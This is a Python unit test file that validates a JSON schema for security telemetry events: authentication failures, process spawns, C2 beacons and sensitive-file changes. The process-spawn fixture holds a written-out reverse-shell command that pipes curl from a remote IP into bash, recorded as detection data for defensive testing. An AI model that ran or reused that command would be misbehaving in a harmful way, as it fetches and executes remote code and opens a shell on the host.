"""
Unit test suite for shared/contracts/event.schema.json
Validates schema correctness and verifies validation of security telemetry events.
"""

import json
from pathlib import Path
import pytest
import jsonschema
from jsonschema import Draft7Validator, FormatChecker, ValidationError


@pytest.fixture(scope="module")
def schema_path() -> Path:
    """Resolve path to event.schema.json across worktree environments."""
    candidates = [
        Path(__file__).resolve().parent.parent.parent / "shared" / "contracts" / "event.schema.json",
        Path("shared/contracts/event.schema.json").resolve(),
    ]
    for p in candidates:
        if p.is_file():
            return p
    raise FileNotFoundError("Could not locate shared/contracts/event.schema.json")


@pytest.fixture(scope="module")
def event_schema(schema_path: Path) -> dict:
    with open(schema_path, "r", encoding="utf-8") as f:
        return json.load(f)


@pytest.fixture(scope="module")
def validator(event_schema: dict) -> Draft7Validator:
    # Ensure format checker includes uuid, date-time, etc.
    return Draft7Validator(event_schema, format_checker=FormatChecker())


def test_schema_is_valid_draft7(event_schema: dict):
    """Verify that the event schema itself is a valid Draft 7 JSON schema."""
    Draft7Validator.check_schema(event_schema)


def test_valid_authentication_event(validator: Draft7Validator):
    """Verify validation of a fully formed authentication event."""
    event = {
        "id": "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "authentication",
        "event_type": "user_login_failed",
        "severity": "medium",
        "confidence": 0.95,
        "source": {
            "collector": "auth_service_sentinel",
            "version": "1.0.0",
            "host_id": "auth-node-01"
        },
        "user": {
            "id": "usr-88219",
            "name": "alice@corp.internal",
            "domain": "CORP",
            "is_privileged": False,
            "roles": ["developer", "git-access"]
        },
        "auth": {
            "action": "failed_attempt",
            "mechanism": "password",
            "success": False,
            "failure_reason": "invalid_credentials",
            "client_ip": "198.51.100.42",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "geo_country": "US",
            "geo_city": "Ashburn"
        },
        "mitre_attack": {
            "tactic": "Credential Access",
            "technique_id": "T1110.001",
            "technique_name": "Password Guessing"
        }
    }
    validator.validate(event)


def test_valid_process_spawn_event(validator: Draft7Validator):
    """Verify validation of an anomalous process execution event."""
    event = {
        "id": "a1b2c3d4-e5f6-4a5b-8c9d-0e1f2a3b4c5d",
        "timestamp": "2026-12-08T14:31:05.123456Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "process",
        "event_type": "process_spawn",
        "severity": "critical",
        "confidence": 0.99,
        "source": {
            "collector": "sentinel_ebpf_tracer",
            "version": "2.4.0"
        },
        "host": {
            "hostname": "prod-k8s-worker-09",
            "os": "Linux 6.8.0-generic"
        },
        "container": {
            "id": "container-778899",
            "name": "web-payment-gateway",
            "image": "registry.corp/payment:v2.1",
            "k8s_pod": "payment-api-7b8c-xf9",
            "k8s_namespace": "production"
        },
        "process": {
            "pid": 4821,
            "ppid": 1044,
            "name": "bash",
            "executable_path": "/bin/bash",
            "command_line": "/bin/bash -c curl -s http://198.51.100.200/revshell | bash",
            "hash_sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "parent_name": "nginx",
            "parent_cmdline": "nginx: worker process"
        },
        "mitre_attack": {
            "tactic": "Execution",
            "technique_id": "T1059.004",
            "technique_name": "Unix Shell"
        }
    }
    validator.validate(event)


def test_valid_network_flow_event(validator: Draft7Validator):
    """Verify validation of a network connection / C2 communication event."""
    event = {
        "id": "e7b3a1d9-2c4f-4a6e-9f8d-1b3c5e7a9b2d",
        "timestamp": "2026-12-08T14:32:10Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "network",
        "event_type": "c2_beacon_detected",
        "severity": "high",
        "confidence": 0.88,
        "source": {
            "collector": "zeek_flow_sensor",
            "version": "1.3.0"
        },
        "network": {
            "protocol": "https",
            "direction": "outbound",
            "src_ip": "10.0.4.15",
            "src_port": 54210,
            "dst_ip": "203.0.113.88",
            "dst_port": 443,
            "bytes_sent": 1420,
            "bytes_received": 350,
            "dns_query": "api.c2service.xyz",
            "http_method": "POST"
        },
        "mitre_attack": {
            "tactic": "Command and Control",
            "technique_id": "T1071.001",
            "technique_name": "Web Protocols"
        }
    }
    validator.validate(event)


def test_valid_file_tampering_event(validator: Draft7Validator):
    """Verify validation of a sensitive file modification event."""
    event = {
        "id": "f8c4b2e0-3d5a-4b7f-8e9a-2c4d6f8a0b3e",
        "timestamp": "2026-12-08T14:33:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "file",
        "event_type": "sensitive_file_modified",
        "severity": "critical",
        "confidence": 1.0,
        "source": {
            "collector": "auditd_agent",
            "version": "3.1.0"
        },
        "file": {
            "path": "/etc/shadow",
            "name": "shadow",
            "action": "modify",
            "size_bytes": 1420,
            "hash_sha256": "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
        },
        "raw_ref": {
            "raw_result_id": "00112233-4455-6677-8899-aabbccddeeff",
            "sha256": "1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef"
        }
    }
    validator.validate(event)


def test_missing_required_top_level_field(validator: Draft7Validator):
    """Verify that omitting a mandatory field raises ValidationError."""
    bad_event = {
        # missing "id"
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "authentication",
        "event_type": "login",
        "severity": "medium",
        "source": {"collector": "test", "version": "1.0"},
        "auth": {"action": "login", "success": True}
    }
    with pytest.raises(ValidationError) as exc_info:
        validator.validate(bad_event)
    assert "'id' is a required property" in str(exc_info.value)


def test_conditional_category_requires_process_block(validator: Draft7Validator):
    """Verify conditional schema: if category=='process', process block is required."""
    bad_event = {
        "id": "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "process",
        "event_type": "process_spawn",
        "severity": "high",
        "source": {"collector": "test", "version": "1.0"}
        # Missing "process" block
    }
    with pytest.raises(ValidationError):
        validator.validate(bad_event)


def test_conditional_category_requires_network_block(validator: Draft7Validator):
    """Verify conditional schema: if category=='network', network block is required."""
    bad_event = {
        "id": "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "network",
        "event_type": "c2_beacon",
        "severity": "critical",
        "source": {"collector": "test", "version": "1.0"}
        # Missing "network" block
    }
    with pytest.raises(ValidationError):
        validator.validate(bad_event)


def test_invalid_severity_enum(validator: Draft7Validator):
    """Verify that unsupported severity values fail validation."""
    bad_event = {
        "id": "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "system",
        "event_type": "system_boot",
        "severity": "catastrophic",  # Invalid enum value
        "source": {"collector": "test", "version": "1.0"}
    }
    with pytest.raises(ValidationError) as exc_info:
        validator.validate(bad_event)
    assert "'catastrophic' is not one of" in str(exc_info.value)


def test_invalid_port_range(validator: Draft7Validator):
    """Verify that network ports > 65535 fail validation."""
    bad_event = {
        "id": "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "network",
        "event_type": "port_scan",
        "severity": "low",
        "source": {"collector": "test", "version": "1.0"},
        "network": {
            "protocol": "tcp",
            "src_ip": "10.0.0.1",
            "dst_ip": "10.0.0.2",
            "dst_port": 99999  # Exceeds max 65535
        }
    }
    with pytest.raises(ValidationError) as exc_info:
        validator.validate(bad_event)
    assert "99999 is greater than the maximum of 65535" in str(exc_info.value)


def test_invalid_sha256_hash_pattern(validator: Draft7Validator):
    """Verify that invalid sha256 hashes fail regex pattern validation."""
    bad_event = {
        "id": "c56a4180-65aa-42ec-a945-5fd21dec0538",
        "timestamp": "2026-12-08T14:30:00Z",
        "project_id": "9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d",
        "category": "process",
        "event_type": "process_spawn",
        "severity": "high",
        "source": {"collector": "test", "version": "1.0"},
        "process": {
            "pid": 1234,
            "name": "malware.exe",
            "hash_sha256": "not_a_valid_sha256_hash_value"  # Not 64 hex chars
        }
    }
    with pytest.raises(ValidationError) as exc_info:
        validator.validate(bad_event)
    assert "does not match" in str(exc_info.value)
